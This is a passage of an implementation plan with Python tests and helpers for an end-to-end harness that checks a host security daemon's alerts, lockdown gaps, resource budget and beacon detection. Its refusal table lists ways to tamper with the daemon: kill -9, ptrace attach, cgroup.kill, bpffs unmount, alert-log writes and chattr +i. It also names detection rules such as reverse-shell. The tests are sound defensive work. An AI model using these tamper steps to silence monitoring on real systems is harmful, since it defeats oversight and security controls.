    assert not pid1.matches(an_alert("self-guard", "denied", pid=42, event={"guard": "signal"}), row)


def test_unexpected_alerts_carry_the_row_but_match_no_expectation() -> None:
    row = a_row({42})
    alerts = [
        an_alert("exec-tmp", "would-deny", pid=42),
        an_alert("exec-deleted", "denied", pid=42),
        an_alert("module-load", pid=9),
    ]
    expects = [rows.Expect("exec-tmp", "would-deny")]

    assert rows.missing(alerts, row, expects) == []
    assert [a["rule"] for a in rows.found(alerts, row, expects[0])] == ["exec-tmp"]
    assert [a["rule"] for a in rows.unexpected(alerts, row, expects)] == ["exec-deleted"]
    assert rows.missing(alerts, row, [rows.Expect("exec-tmp", "denied")]) == [rows.Expect("exec-tmp", "denied")]


def test_the_watch_polls_until_the_alert_then_settles() -> None:
    clock = FakeClock()
    row = a_row({42})
    store = FakeStore(clock, [(2.5, an_alert("exec-tmp", "would-deny", pid=42))])
    watch = rows.AlertWatch(store.fetch, clock=clock.now, sleep=clock.sleep)

    hits = watch.wait(row, [rows.Expect("exec-tmp", "would-deny")], timeout=10, settle=3)

    assert [a["rule"] for a in hits["exec-tmp"]] == ["exec-tmp"]
    assert clock.t == 6.0  # polls a second apart until 3 s, then the settle
    assert row.expected == [rows.Expect("exec-tmp", "would-deny")]
    assert set(store.cursors) == {row.cursor}


def test_the_watch_times_out_with_what_it_saw() -> None:
    clock = FakeClock()
    store = FakeStore(clock, [(0, an_alert("module-load", pid=9))])
    watch = rows.AlertWatch(store.fetch, clock=clock.now, sleep=clock.sleep)

    with pytest.raises(AssertionError, match=r"no exec-tmp carrying g203-ab .* within 5s(.|\n)*module-load"):
        watch.wait(a_row({42}), [rows.Expect("exec-tmp")], timeout=5)


def test_the_settle_check_fails_on_another_alert_carrying_the_row() -> None:
    clock = FakeClock()
    store = FakeStore(clock, [
        (0, an_alert("exec-tmp", "would-deny", pid=42)),
        (1.5, an_alert("exec-deleted", "denied", pid=42)),
    ])
    watch = rows.AlertWatch(store.fetch, clock=clock.now, sleep=clock.sleep)

    with pytest.raises(AssertionError, match="other alerts carried the row(.|\n)*exec-deleted"):
        watch.wait(a_row({42}), [rows.Expect("exec-tmp", "would-deny")], settle=3)


def test_a_later_step_of_a_row_does_not_flag_its_earlier_alerts() -> None:
    clock = FakeClock()
    row = a_row({42})
    row.marks.append("Q1")
    store = FakeStore(clock, [
        (0, an_alert("reverse-shell", "frozen", pid=42)),
        (10, an_alert("quarantine-expired", "killed", event={"quarantine": "Q1"})),
    ])
    watch = rows.AlertWatch(store.fetch, clock=clock.now, sleep=clock.sleep)

    watch.wait(row, [rows.Expect("reverse-shell", "frozen")])
    # The freeze alert carries the row too; the second step's settle check must not flag it.
    watch.wait(row, [rows.Expect("quarantine-expired", "killed", event={"quarantine": "Q1"})], timeout=20)
    assert clock.t == 13.0


def test_absent_fails_on_a_forbidden_alert_and_on_an_unexpected_one() -> None:
    clock = FakeClock()
    row = a_row({42})

    forbidden = rows.AlertWatch(
        FakeStore(clock, [(0, an_alert("self-guard", pid=1, event={"guard": "signal"}))]).fetch,
        clock=clock.now, sleep=clock.sleep,
    )
    with pytest.raises(AssertionError, match="must not be"):
        forbidden.absent(row, [rows.Expect("self-guard", where=lambda a: a["process"]["pid"] == 1)])
    carried = rows.AlertWatch(FakeStore(clock, [(0, an_alert("module-load", pid=42))]).fetch, clock=clock.now, sleep=clock.sleep)
    with pytest.raises(AssertionError, match="other alerts carried the row"):
        carried.absent(row)
    assert rows.AlertWatch(FakeStore(clock, []).fetch, clock=clock.now, sleep=clock.sleep).absent(row) == []


def test_a_quarantine_names_its_cgroup_and_record() -> None:
    q = rows.Frozen("01JX", 42, "g206-ab.service", "tester", {})

    assert q.cgroup == "/sys/fs/cgroup/aios-sentinel.slice/q-01JX"
    assert q.record == "/run/aios-sentinel/quarantine/01JX.json"


def test_the_invariants_name_every_breach() -> None:
    base = rows.Invariants("812", "4123456", rows.Cursor("h", "2026-12-04T12:00:00.000Z", "s=1"))
    good = {"NRestarts": "0", "MainPID": "812", "ExecMainStartTimestampMonotonic": "4123456", "ActiveState": "active"}

    assert rows.INVARIANT_PROPS == ("NRestarts", "MainPID", "ExecMainStartTimestampMonotonic", "ActiveState")
    assert rows.invariant_problems(base, good, []) == []
    bad = {"NRestarts": "1", "MainPID": "990", "ExecMainStartTimestampMonotonic": "9", "ActiveState": "activating"}
    problems = rows.invariant_problems(base, bad, [an_alert("unclean-restart"), an_alert("exec-tmp")])
    assert problems[:4] == [
        "NRestarts=1, want 0",
        "MainPID 812 → 990: the daemon was replaced",
        "ExecMainStartTimestampMonotonic 4123456 → 9: the daemon was started again",
        "ActiveState=activating, want active",
    ]
    assert problems[4].startswith("alerts since the gauntlet started:") and "unclean-restart" in problems[4]
    assert "exec-tmp" not in problems[4]
```

- [ ] **Step 2: Run them and see them fail**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py -k 'cursor_holds or one_per_line or carried or expectation or unexpected_alerts or watch or settle or later_step or absent or quarantine_names or invariants'`
Expected: 12 failed with `AttributeError: module 'e2e.rows' has no attribute 'Cursor'` (and `parse_cursor`, `CURSOR_CMD`, `parse_alerts`, `AlertWatch`, `Frozen`, `Invariants`).

- [ ] **Step 3: Implement**

In `tests/e2e/rows.py`, replace the imports with:

```python
from __future__ import annotations

import datetime as dt
import json
import re
import secrets
import shlex
import time
from dataclasses import dataclass, field
from typing import Callable, Iterable, Sequence

from .serial import Result
```

and append:

```python
@dataclass(frozen=True)
class Cursor:
    """Where a row starts (S5 §4.2): the newest alert's hash and timestamp, and the journal's
    last entry (for the failure dump)."""

    alert: str
    ts: str
    journal: str


# The alerts' cursor, then the journal's last entry with its cursor line.
CURSOR_CMD = f"{shlex.join(driver('alerts.py', 'cursor'))}; journalctl -n1 -o cat --show-cursor --no-pager"


def parse_cursor(output: str) -> Cursor:
    alert = ts = journal = ""
    for line in output.splitlines():
        line = line.strip()
        if not alert and line.startswith("{"):
            head = json.loads(line)
            alert, ts = head["hash"], head["ts"]
        elif line.startswith("-- cursor: "):
            journal = line.removeprefix("-- cursor: ")
    if not alert:
        raise AssertionError(f"no alert cursor in:\n{output}")
    return Cursor(alert, ts, journal)


def parse_alerts(output: str) -> list[dict]:
    """The alerts drivers/alerts.py printed, one JSON object per line."""
    return [json.loads(line) for line in (raw.strip() for raw in output.splitlines()) if line.startswith("{")]


def alert_seconds(alert: dict) -> float:
    """An alert's ts ("2026-12-04T12:00:01.500Z", UTC) in seconds since the epoch: the
    daemon's clock, for intervals the console's latency must not blur."""
    return dt.datetime.fromisoformat(alert["ts"].replace("Z", "+00:00")).timestamp()


def summarize(alerts: Iterable[dict]) -> str:
    lines = []
    for a in alerts:
        process = a.get("process") or {}
        event = json.dumps(a.get("event") or {}, sort_keys=True)
        lines.append(
            f"  {a.get('rule')} {a.get('outcome')} pid={process.get('pid')} "
            f"argv={process.get('argv', '')!r} event={event[:240]} message={a.get('message', '')[:160]!r}"
        )
    return "\n".join(lines) or "  (none)"


@dataclass
class Row:
    """One gauntlet row: its token and cursor, the pids it announced, other strings that name
    it in an alert (a quarantine id), and every alert it expects so far."""

    name: str
    token: str
    cursor: Cursor
    pids: set[int] = field(default_factory=set)
    marks: list[str] = field(default_factory=list)
    expected: list[Expect] = field(default_factory=list)

    def carries(self, alert: dict) -> bool:
        """Whether the alert is this row's: its process is one of the row's pids, or its
        process (argv, unit), event or message names the token or a mark (S5 §4.2)."""
        process = alert.get("process") or {}
        if process.get("pid") in self.pids:
            return True
        text = json.dumps([process, alert.get("event"), alert.get("message", "")])
        return any(t in text for t in (self.token, *self.marks))


@dataclass(frozen=True)
class Expect:
    """One alert a row expects: its rule id, and its outcome and event fields where given. The
    key is the row's pid or token (Row.carries), never the rule id alone (S5 §4.2) — except
    where `where` replaces it for an alert that carries neither (a lockdown gap's length, PID
    1 as the sender of systemctl kill's signal)."""

    rule: str
    outcome: str | None = None
    event: dict = field(default_factory=dict)
    where: Callable[[dict], bool] | None = None

    def matches(self, alert: dict, row: Row) -> bool:
        if alert.get("rule") != self.rule:
            return False
        if self.outcome is not None and alert.get("outcome") != self.outcome:
            return False
        event = alert.get("event") or {}
        if any(event.get(k) != v for k, v in self.event.items()):
            return False
        return self.where(alert) if self.where is not None else row.carries(alert)


def missing(alerts: Sequence[dict], row: Row, expects: Sequence[Expect]) -> list[Expect]:
    return [e for e in expects if not any(e.matches(a, row) for a in alerts)]


def found(alerts: Sequence[dict], row: Row, expect: Expect) -> list[dict]:
    return [a for a in alerts if expect.matches(a, row)]


def unexpected(alerts: Sequence[dict], row: Row, expects: Sequence[Expect]) -> list[dict]:
    """The alerts that carry the row but match none of its expectations (the settle check)."""
    return [a for a in alerts if row.carries(a) and not any(e.matches(a, row) for e in expects)]


class AlertWatch:
    """S5 §4.2's assertion loop over fetch(cursor) -> the alerts after it."""

    def __init__(
        self,
        fetch: Callable[[Cursor], list[dict]],
        *,
        clock: Callable[[], float] = time.monotonic,
        sleep: Callable[[float], None] = time.sleep,
        interval: float = 1.0,
    ):
        self.fetch, self.clock, self.sleep, self.interval = fetch, clock, sleep, interval

    def wait(self, row: Row, expects: Sequence[Expect], timeout: float = 30.0, settle: float = 3.0) -> dict[str, list[dict]]:
        """Poll until every expected alert is in, wait `settle`, read again, and fail if any
        alert the row did not expect carried it. Returns the matching alerts by rule."""
        row.expected.extend(expects)
        deadline = self.clock() + timeout
        while True:
            alerts = self.fetch(row.cursor)
            lacking = missing(alerts, row, expects)
            if not lacking:
                break
            if self.clock() >= deadline:
                raise AssertionError(
                    f"{row.name}: no {', '.join(e.rule for e in lacking)} carrying {row.token} "
                    f"(pids {sorted(row.pids)}) within {timeout:.0f}s; alerts since the cursor:\n"
                    f"{summarize(alerts)}"
                )
            self.sleep(self.interval)
        self.sleep(settle)
        alerts = self.fetch(row.cursor)
        extra = unexpected(alerts, row, row.expected)
        if extra:
            raise AssertionError(f"{row.name}: other alerts carried the row:\n{summarize(extra)}")
        return {e.rule: found(alerts, row, e) for e in expects}

    def absent(self, row: Row, expects: Sequence[Expect] = (), settle: float = 3.0) -> list[dict]:
        """After `settle`: none of `expects` was raised, and nothing the row did not expect
        carried it."""
        self.sleep(settle)
        alerts = self.fetch(row.cursor)
        hits = [a for a in alerts if any(e.matches(a, row) for e in expects)]
        if hits:
            raise AssertionError(f"{row.name}: alerts that must not be:\n{summarize(hits)}")
        extra = unexpected(alerts, row, row.expected)
        if extra:
            raise AssertionError(f"{row.name}: other alerts carried the row:\n{summarize(extra)}")
        return alerts


@dataclass(frozen=True)
class Frozen:
    """A quarantine a row caused (core spec §6): its id is the freezing alert's id."""

    id: str
    pid: int
    unit: str
    user: str | None
    alert: dict

    @property
    def cgroup(self) -> str:
        return f"{QUARANTINE_SLICE}/q-{self.id}"

    @property
    def record(self) -> str:
        return f"{RUN_QUARANTINE}/{self.id}.json"


# S5 §4.2's global invariants, checked after every row until the SysRq row.
INVARIANT_PROPS = ("NRestarts", "MainPID", "ExecMainStartTimestampMonotonic", "ActiveState")
FORBIDDEN_RULES = ("unclean-restart", "sensor-overflow", "lockdown-gap")


@dataclass(frozen=True)
class Invariants:
    """The daemon the gauntlet started with, and the cursor of that moment."""

    main_pid: str
    start: str
    cursor: Cursor


def invariant_problems(base: Invariants, props: dict[str, str], alerts: Sequence[dict]) -> list[str]:
    """What breaks S5 §4.2's global invariants: a restart, another daemon, a unit not active,
    or an unclean-restart, sensor-overflow or lockdown-gap alert since the gauntlet started."""
    problems = []
    if props.get("NRestarts") != "0":
        problems.append(f"NRestarts={props.get('NRestarts')}, want 0")
    if props.get("MainPID") != base.main_pid:
        problems.append(f"MainPID {base.main_pid} → {props.get('MainPID')}: the daemon was replaced")
    if props.get("ExecMainStartTimestampMonotonic") != base.start:
        problems.append(
            f"ExecMainStartTimestampMonotonic {base.start} → {props.get('ExecMainStartTimestampMonotonic')}: "
            "the daemon was started again"
        )
    if props.get("ActiveState") != "active":
        problems.append(f"ActiveState={props.get('ActiveState')}, want active")
    bad = [a for a in alerts if a.get("rule") in FORBIDDEN_RULES]
    if bad:
        problems.append(f"alerts since the gauntlet started:\n{summarize(bad)}")
    return problems
```

- [ ] **Step 4: Run them and see them pass**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `74 passed`.

- [ ] **Step 5: Commit**

```bash
make check
git add tests/e2e/rows.py tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
test(e2e): the gauntlet's cursor, matching, settle check and global invariants (S5 §4.2)

An alert is a row's when its process is one of the row's pids or it names the
row's token or a mark, never by rule id alone; the watch polls, settles, and
fails on any alert carrying the row that the row did not expect. The global
invariants name a restart, another daemon, or an unclean-restart,
sensor-overflow or lockdown-gap since the gauntlet started.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 15: Row mechanics III — storm brake, refusal table, budget, SysRq, shutdown and beacon checks, the failure dump

**Files:**
- Modify: `tests/e2e/rows.py` (imports; `StormBrake`, `BUDGET_CPU_PERCENT`, `BUDGET_RSS_KIB`, `cpu_percent`, `budget_problems`, `sysrq_problems`, `shutdown_problems`, `gap_in`, `since_beat_in`, `beacon_problems`, `Refusal`, `REFUSALS`, `fill`, `dump_commands`, `render_dump`, `resync`)
- Modify: `tests/e2e/test_gauntlet_unit.py` (imports; new tests at the end of the rows section)

s4-v2 4.2: "Storm brake. At most four automatic actions in any minute." "Failure dump. `sentinel alerts --json`, `sentinel status` and the journal since the row's cursor" (`--limit 50` keeps the console short). 4.3 step 4: "Refusal sweep (one table-driven test, each case refused with its alert and the daemon untouched): `kill -9`, `systemctl kill -s KILL`/`TERM`, `systemctl stop` of the unit and of `aios_sentinel.slice`, `cgroup.kill`/`cgroup.freeze`/`memory.max` on its cgroup and slice, a move of its pid, `oom_score_adj`, ptrace attach, a BPF fd by id, `BPF_OBJ_GET` of a pin, a kprobe load, bpffs unmount, a write to the alert log, a hardlink and a bind-mount write into a guarded directory, `chattr +i` on the alert log" — `REFUSALS` is that table, one entry per case, with how each is refused and which self-guard alert it raises (systemd refuses the two stops before anything reaches the daemon, so they raise none). Steps 5–7 give the budget, the SysRq gap and the shutdown probe's bounds; step 2 the beacon (host counted ≥ 6 accepts). After a failed row the shell may still be running its command: `resync` interrupts it.

- [ ] **Step 1: Write the failing tests**

In `tests/e2e/test_gauntlet_unit.py`, replace `from .serial import Result` with

```python
from .serial import Result, Serial, SerialTimeout, Shell
from .test_harness_unit import SENTINEL_LINE, FakeConsole, shell_replies
```

and append to the rows section:

```python
def test_the_storm_brake_spaces_actions_to_four_a_minute() -> None:
    clock = FakeClock()
    brake = rows.StormBrake(clock=clock.now, sleep=clock.sleep)

    assert [brake.acquire() for _ in range(4)] == [0.0, 0.0, 0.0, 0.0]
    clock.t = 10.0
    assert brake.acquire() == 50.0 and clock.t == 60.0  # the first four age out at 60 s
    clock.t = 70.0
    assert brake.acquire(2) == 0.0  # 60, 70, 70
    assert brake.acquire(2) == 50.0 and clock.t == 120.0  # waits for 60 to age out
    with pytest.raises(ValueError):
        brake.acquire(5)


def test_the_budget_is_cpu_over_wall_time_and_rss_with_its_breakdown() -> None:
    m = {"pid0": 5, "pid1": 5, "usage_usec0": 1_000_000, "usage_usec1": 1_300_000, "wall_s": 60.0,
         "rss_kib": 30_000, "rss_anon_kib": 10_000, "rss_file_kib": 20_000, "rss_shmem_kib": 0}

    assert rows.cpu_percent(m) == pytest.approx(0.5)
    assert rows.budget_problems(m) == []
    assert rows.budget_problems({**m, "usage_usec1": 1_600_000}) == ["idle CPU 1.00 % of one core (budget < 1.0 %)"]
    over = rows.budget_problems({**m, "rss_kib": 69_632, "rss_anon_kib": 20_480, "rss_file_kib": 49_152})
    assert over == [
        "RSS 68.0 MiB (budget ≤ 64 MiB): anon 20.0 MiB, file 48.0 MiB (the EVENTS and COMMITS ring "
        "mappings), shmem 0.0 MiB"
    ]
    assert rows.budget_problems({**m, "pid1": 6})[0].startswith("sentineld restarted")
    assert rows.budget_problems({**m, "wall_s": 10.0, "usage_usec1": 1_000_000})[0].startswith("the measurement lasted")


def test_the_sysrq_result_is_checked_against_the_gap() -> None:
    good = {"restarted_after": 0.4, "probe_at": 7.0, "copy": 1, "usr": 0, "connect": 1,
            "controls": {"copy": 0, "usr": 0, "connect": 0}}

    assert rows.sysrq_problems(good) == []
    assert rows.sysrq_problems({**good, "connect": 0}) == [
        "a connect to the host during the gap gave errno 0, not EPERM"
    ]
    assert rows.sysrq_problems({**good, "copy": 0}) == ["an exec off /usr during the gap gave errno 0, not EPERM"]
    assert "namespace copy" in rows.sysrq_problems({**good, "usr": 1})[0]
    assert "outside the gap" in rows.sysrq_problems({**good, "probe_at": 3.0})[0]
    assert "not at once" in rows.sysrq_problems({**good, "restarted_after": 9.0})[0]
    assert "positive controls" in rows.sysrq_problems({**good, "controls": {"copy": 0, "usr": 0, "connect": 111}})[0]


def test_the_shutdown_result_is_checked_against_the_broadcast() -> None:
    good = {"early": {"at": 1.0, "copy": 0, "connect": 0}, "late": {"at": 7.0, "copy": 1, "connect": 1}, "exitrd": False}

    assert rows.shutdown_problems(good) == []
    assert "positive controls" in rows.shutdown_problems({**good, "early": {"at": 1.0, "copy": 0, "connect": 101}})[0]
    assert "did not hold" in rows.shutdown_problems({**good, "late": {"at": 7.0, "copy": 0, "connect": 1}})[0]
    assert "too late" in rows.shutdown_problems({**good, "early": {"at": 4.0, "copy": 0, "connect": 0}})[0]
    assert "too early" in rows.shutdown_problems({**good, "late": {"at": 5.2, "copy": 1, "connect": 1}})[0]
    assert "exitrd" in rows.shutdown_problems({**good, "exitrd": True})[0]


def test_gap_and_heartbeat_keys_take_only_the_drop_ins_lengths() -> None:
    gap = rows.gap_in(15_000, 90_000)
    assert gap({"event": {"on": "lockdown", "gapMs": 20_400}})
    assert not gap({"event": {"on": "lockdown", "gapMs": 1_100}})
    beat = rows.since_beat_in(15_000, 90_000)
    assert beat({"event": {"on": "start", "sinceHeartbeatMs": 20_100}})
    assert not beat({"event": {"on": "start", "sinceHeartbeatMs": 900}})


def test_the_beacon_check_counts_accepts_and_measures_the_cadence() -> None:
    # 5 s ± 300 ms, alternating: a mean of 5 s and a CoV of 0.12.
    attempts = [[n, 1000 + (n - 1) * 5000 + (300 if n % 2 else -300), 0] for n in range(1, 9)]
    report = {"pid": 77, "token": "g213-ab", "attempts": attempts}

    assert rows.beacon_problems(report, accepted=8, pid=77) == []
    assert rows.beacon_problems(report, accepted=2, pid=77) == ["the host accepted 2 connections, want ≥ 6"]
    assert "not the beacon's" in rows.beacon_problems(report, accepted=8, pid=78)[0]
    slow = {**report, "attempts": [[n, n * 9000, 0] for n in range(1, 9)]}
    assert rows.beacon_problems(slow, accepted=8, pid=77) == ["mean interval 9000 ms, want 5000 ± 15 %"]


def test_the_refusal_table_is_s4_v2s_sweep() -> None:
    assert [r.name for r in rows.REFUSALS] == [
        "kill -9", "systemctl kill -s KILL", "systemctl kill -s TERM", "systemctl stop the unit",
        "systemctl stop the slice", "cgroup.kill of its cgroup", "cgroup.kill of its slice",
        "cgroup.freeze of its cgroup", "cgroup.freeze of its slice", "memory.max of its cgroup",
        "memory.max of its slice", "a move of its pid", "oom_score_adj", "ptrace attach", "a BPF fd by id",
        "BPF_OBJ_GET of a pin", "a kprobe load", "bpffs unmount", "a write to the alert log",
        "a hardlink to the alert log", "a write through a bind mount of the store", "chattr +i on the alert log",
    ]
    for r in rows.REFUSALS:
        assert r.kind in ("helper", "maps", "command", "manager", "systemd"), r.name
        if r.kind == "systemd":
            assert r.guard is None and r.output == "Operation refused", r.name
        else:
            assert r.guard is not None, r.name
        if r.kind == "helper":
            assert r.step and "{token}" in r.argv and r.argv[0].startswith("/run/gauntlet/bin/"), r.name


def test_every_refusal_placeholder_is_one_the_sweep_fills() -> None:
    values = {k: f"<{k}>" for k in ("pid", "cgroup", "slice", "store", "pin", "token", "dest", "view", "link")}
    for r in rows.REFUSALS:
        for text in (*r.argv, r.setup, r.cleanup):
            filled = rows.fill(text, values)
            assert "{" not in filled and "}" not in filled, (r.name, filled)
    move = next(r for r in rows.REFUSALS if r.name == "a move of its pid")
    assert [rows.fill(a, values) for a in move.argv] == [
        "/run/gauntlet/bin/try_write", "write", "<dest>/cgroup.procs", "<token>", "<pid>"
    ]


def test_the_failure_dump_covers_alerts_status_and_the_journal_since_the_cursor() -> None:
    cmds = rows.dump_commands(rows.Cursor("h", "2026-12-04T12:00:00.000Z", "s=1;i=2"))

    assert [cmd for _, cmd in cmds] == [
        "sentinel alerts --json --limit 50",
        "sentinel status",
        "journalctl --no-pager --after-cursor='s=1;i=2' | tail -n 400",
    ]
    assert rows.dump_commands(None)[-1][1] == "journalctl -b --no-pager | tail -n 400"
    text = rows.render_dump("test_201", [("sentinel status", 0, "health ok"), ("the dump stopped", None, "closed")])
    assert text.startswith("# gauntlet failure dump: test_201\n")
    assert "## sentinel status (exit 0)\n\nhealth ok\n" in text and "## the dump stopped\n\nclosed\n" in text


def test_resync_interrupts_a_hung_command_and_waits_for_a_fresh_result(tmp_path: Path) -> None:
    sock_path = tmp_path / "serial.sock"
    replies = shell_replies({"true": (0, "")})

    def on_line(line: str) -> bytes:
        line = line.lstrip("\x03")
        match = SENTINEL_LINE.match(line)
        return replies(line) if match and match.group(2) == "true" else b""  # the row's command hangs

    console = FakeConsole(sock_path, on_line=on_line)
    shell = Shell(Serial.connect(sock_path, timeout=5))
    with pytest.raises(SerialTimeout):
        shell.run("sleep 600", 0.5)

    rows.resync(shell, 5)

    assert b"\x03" in console.received
    assert SENTINEL_LINE.match(console.lines[-1].lstrip("\x03")).group(2) == "true"
    shell.serial.close()
    console.join()
```

- [ ] **Step 2: Run them and see them fail**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py -k 'storm or budget_is or sysrq_result or shutdown_result or keys_take or beacon_check or refusal or failure_dump or resync'`
Expected: 10 failed with `AttributeError: module 'e2e.rows' has no attribute 'StormBrake'` (and the others).

- [ ] **Step 3: Implement**

In `tests/e2e/rows.py`, change the imports to:

```python
from __future__ import annotations

import datetime as dt
import json
import re
import secrets
import shlex
import statistics
import time
from dataclasses import dataclass, field
from typing import Callable, Iterable, Sequence

from .serial import Result, Shell
```

and append:

```python
class StormBrake:
    """At most `limit` automatic actions (freezes and kills) in any `window` seconds: one
    under the daemon's default storm_brake of 5 per minute (core spec §6), so no row is braked
    by the rows before it (S5 §4.2)."""

    def __init__(
        self,
        limit: int = 4,
        window: float = 60.0,
        *,
        clock: Callable[[], float] = time.monotonic,
        sleep: Callable[[float], None] = time.sleep,
    ):
        self.limit, self.window, self.clock, self.sleep = limit, window, clock, sleep
        self.times: list[float] = []

    def acquire(self, n: int = 1) -> float:
        """Wait until `n` more actions fit, record them now, return the seconds waited."""
        if not 1 <= n <= self.limit:
            raise ValueError(f"{n} actions never fit in {self.limit} per window")
        waited = 0.0
        while True:
            now = self.clock()
            self.times = [t for t in self.times if now - t < self.window]
            if len(self.times) + n <= self.limit:
                self.times += [now] * n
                return waited
            # The oldest actions that must age out before n more fit.
            wait = self.times[len(self.times) + n - self.limit - 1] + self.window - now
            self.sleep(wait)
            waited += wait


BUDGET_CPU_PERCENT = 1.0  # of one core, idle, over 60 s (core spec §13)
BUDGET_RSS_KIB = 64 * 1024


def cpu_percent(m: dict) -> float:
    """sentineld's CPU over drivers/budget.py's measurement, in % of one core."""
    return (m["usage_usec1"] - m["usage_usec0"]) / 1e6 / m["wall_s"] * 100


def budget_problems(m: dict) -> list[str]:
    """What drivers/budget.py's numbers say is over core spec §13's budget. An RSS over it is
    named with its breakdown: RssFile holds the EVENTS and COMMITS ring mappings."""
    problems = []
    if m["pid0"] != m["pid1"]:
        problems.append(f"sentineld restarted during the measurement (pid {m['pid0']} → {m['pid1']})")
    if m["wall_s"] < 55:
        problems.append(f"the measurement lasted {m['wall_s']:.1f} s, not 60")
    cpu = cpu_percent(m)
    if cpu >= BUDGET_CPU_PERCENT:
        problems.append(f"idle CPU {cpu:.2f} % of one core (budget < {BUDGET_CPU_PERCENT} %)")
    if m["rss_kib"] > BUDGET_RSS_KIB:
        problems.append(
            f"RSS {m['rss_kib'] / 1024:.1f} MiB (budget ≤ 64 MiB): anon {m['rss_anon_kib'] / 1024:.1f} MiB, "
            f"file {m['rss_file_kib'] / 1024:.1f} MiB (the EVENTS and COMMITS ring mappings), "
            f"shmem {m['rss_shmem_kib'] / 1024:.1f} MiB"
        )
    return problems


def sysrq_problems(r: dict, *, lockdown_after: float = 5.0, restart_sec: float = 20.0) -> list[str]:
    """What drivers/sysrq_probe.py's result says went wrong (S5 §4.3 step 6): the positive
    controls ran before the kill; the probe came back at once (RestartSec=0) and probed inside
    the gap — past lockdown_after, well before the daemon's RestartSec — where the copy in
    /run and the connect were refused with EPERM and /usr ran in the probe's namespace copy
    (PrivateTmp, ProtectSystem: S5 §3.1, binding amendment 8)."""
    problems = []
    if r["controls"] != {"copy": 0, "usr": 0, "connect": 0}:
        problems.append(f"the positive controls before the kill failed: {r['controls']}")
    if r["restarted_after"] > 3:
        problems.append(f"the probe came back {r['restarted_after']:.1f} s after the kill, not at once")
    if not lockdown_after + 1 <= r["probe_at"] <= restart_sec - 5:
        problems.append(
            f"the probes ran {r['probe_at']:.1f} s after the kill, outside the gap "
            f"({lockdown_after + 1:.0f}–{restart_sec - 5:.0f} s)"
        )
    if r["copy"] != EPERM:
        problems.append(f"an exec off /usr during the gap gave errno {r['copy']}, not EPERM")
    if r["connect"] != EPERM:
        problems.append(f"a connect to the host during the gap gave errno {r['connect']}, not EPERM")
    if r["usr"] != 0:
        problems.append(
            f"/usr/bin/true in the PrivateTmp, ProtectSystem probe gave errno {r['usr']} during the gap: the "
            "lockdown refused /usr in a namespace copy (S5 §3.1)"
        )
    return problems


def shutdown_problems(r: dict, *, lockdown_after: float = 5.0) -> list[str]:
    """What drivers/shutdown_probe.py's line says went wrong (S5 §4.3 step 7): before the
    lockdown could arm after systemd-shutdown's broadcast an exec off /usr and a connect went
    through; after it both were refused with EPERM; and no exitrd was built (open question
    12a)."""
    problems = []
    early, late = r["early"], r["late"]
    if early["at"] > lockdown_after - 1.5:
        problems.append(f"the early probes ran {early['at']:.1f} s after the broadcast: too late to see the lockdown off")
    if (early["copy"], early["connect"]) != (0, 0):
        problems.append(
            f"at {early['at']:.1f} s an exec off /usr and a connect gave errno {early['copy']} and "
            f"{early['connect']}: the positive controls failed"
        )
    if late["at"] < lockdown_after + 1:
        problems.append(f"the late probes ran {late['at']:.1f} s after the broadcast: too early for the lockdown")
    if (late["copy"], late["connect"]) != (EPERM, EPERM):
        problems.append(
            f"at {late['at']:.1f} s an exec off /usr and a connect gave errno {late['copy']} and "
            f"{late['connect']}, not EPERM: the lockdown did not hold after the broadcast"
        )
    if r["exitrd"]:
        problems.append(
            "/run/initramfs/shutdown existed at the broadcast: an exitrd runs after the lockdown arms "
            "(S5 §2.8; open question 12a)"
        )
    return problems


def gap_in(low_ms: int, high_ms: int) -> Callable[[dict], bool]:
    """A lockdown-gap alert's key: a gap of a length only the row's RestartSec drop-in makes."""

    def key(alert: dict) -> bool:
        event = alert.get("event") or {}
        return event.get("on") == "lockdown" and low_ms <= event.get("gapMs", -1) <= high_ms

    return key


def since_beat_in(low_ms: int, high_ms: int) -> Callable[[dict], bool]:
    """An unclean-restart alert's key: a last heartbeat as old as only the drop-in makes it."""

    def key(alert: dict) -> bool:
        event = alert.get("event") or {}
        return event.get("on") == "start" and low_ms <= event.get("sinceHeartbeatMs", -1) <= high_ms

    return key


def beacon_problems(report: dict, accepted: int, pid: int, interval_ms: int = 5000) -> list[str]:
    """What drivers/beacon_report.py's attempts and the host's accept count say went wrong: at
    least six connections the host accepted (never counted on the guest's attempt), a mean
    interval within 15 % of the beacon's, a coefficient of variation at most 0.2 (the
    detector's default max_cov)."""
    problems = []
    if report["pid"] != pid:
        problems.append(f"the log is pid {report['pid']}'s, not the beacon's ({pid})")
    opened = [t for _, t, err in report["attempts"] if err == 0]
    if len(opened) < 6:
        problems.append(f"{len(opened)} connects opened in the guest, want ≥ 6")
    if accepted < 6:
        problems.append(f"the host accepted {accepted} connections, want ≥ 6")
    times = [t for _, t, _ in report["attempts"]]
    gaps = [b - a for a, b in zip(times, times[1:])]
    if len(gaps) >= 2:
        mean = statistics.fmean(gaps)
        cov = statistics.pstdev(gaps) / mean
        if not 0.85 * interval_ms <= mean <= 1.15 * interval_ms:
            problems.append(f"mean interval {mean:.0f} ms, want {interval_ms} ± 15 %")
        if cov > 0.2:
            problems.append(f"interval CoV {cov:.3f} > 0.2")
    return problems


@dataclass(frozen=True)
class Refusal:
    """One case of the refusal sweep (S5 §4.3 step 4). `argv`, `setup` and `cleanup` may name
    {pid} (the daemon), {cgroup} and {slice} (its cgroup directories), {store} (the alert log),
    {pin} (one of Sentinel's pins), {token}, {dest} (a cgroup to move it to), {view} (a bind
    of the store's directory) and {link}.
      helper   a gauntlet helper, refused at `step` with EPERM, no success marker
      maps     bpf_tamper map-ids: it runs, and Sentinel's maps are refused with EPERM
      command  a stock command under as_pid.sh: it fails, `output` in what it printed
      manager  systemctl kill: PID 1 sends the signal, so the alert's process is PID 1
      systemd  refused by systemd before anything reaches the daemon: no alert
    `guard` is the critical self-guard alert's event.guard (None: systemd refuses first)."""

    name: str
    kind: str
    argv: tuple[str, ...]
    guard: str | None
    step: str | None = None
    output: str = ""
    setup: str = ""
    cleanup: str = ""


def _write(target: str) -> tuple[str, ...]:
    return (f"{BIN}/try_write", "open", target, "{token}")


